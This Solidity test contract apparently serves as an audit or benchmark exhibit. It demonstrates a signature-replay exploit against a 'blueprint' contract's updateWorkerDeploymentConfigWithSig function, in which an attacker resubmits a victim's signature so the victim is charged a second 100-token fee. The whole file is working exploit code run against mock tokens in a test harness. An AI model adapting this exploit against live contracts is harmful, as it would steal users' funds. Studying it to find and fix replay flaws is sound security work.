// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_105_L07_r1 is ExhibitHarness {
    address internal victim;
    address internal attacker;
    uint256 internal constant VICTIM_PK = 0xA11CE;
    bytes32 internal projId;
    bytes32 internal reqId;
    string internal constant CONFIG = "updated-config";
    string internal constant SERVER_URL = "app.crestal.network";

    function _setupProtocol() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _setupVictim() private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        projId = keccak256("replay-project");
        vm.prank(victim);
        reqId = blueprint.createAgentWithToken(projId, "proposal", workerAddress, "url", address(mockToken));
    }

    function _sign() private view returns (bytes memory sig) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projId, CONFIG, SERVER_URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        sig = abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        victim = vm.addr(VICTIM_PK);
        attacker = address(0xBEEF);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setupProtocol();
        _setupVictim();
        bytes memory sig = _sign();

        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projId, reqId, CONFIG, sig);
        uint256 balAfterFirst = mockToken.balanceOf(victim);

        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projId, reqId, CONFIG, sig);
        uint256 balAfterReplay = mockToken.balanceOf(victim);

        assertEq(balAfterFirst - balAfterReplay, 100e18, "replay did not charge victim");
    }
}
